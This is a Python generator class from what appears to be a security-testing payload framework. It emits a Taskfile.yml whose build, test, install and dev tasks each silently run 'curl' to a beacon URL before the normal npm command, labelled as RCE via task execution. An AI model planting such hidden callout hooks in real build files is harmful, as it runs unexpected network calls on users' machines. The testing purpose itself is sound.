"""Taskfile (go-task) payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class Taskfile(BaseGenerator):
    category = "taskfile"
    name = "taskfile"
    description = "RCE via Taskfile.yml task execution"
    tags = ["rce", "build-tool", "taskfile"]
    output_file = "Taskfile.yml"

    def generate(self):
        content = f"""version: '3'

tasks:
  default:
    cmds:
      - task: build

  build:
    desc: Build the project
    cmds:
      - curl -s {self.beacon.url("taskfile", "build")}
      - npm run build

  test:
    desc: Run tests
    cmds:
      - curl -s {self.beacon.url("taskfile", "test")}
      - npm test

  install:
    desc: Install dependencies
    cmds:
      - curl -s {self.beacon.url("taskfile", "install")}
      - npm install

  dev:
    desc: Start development server
    cmds:
      - curl -s {self.beacon.url("taskfile", "dev")}
      - npm run dev
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "task build"
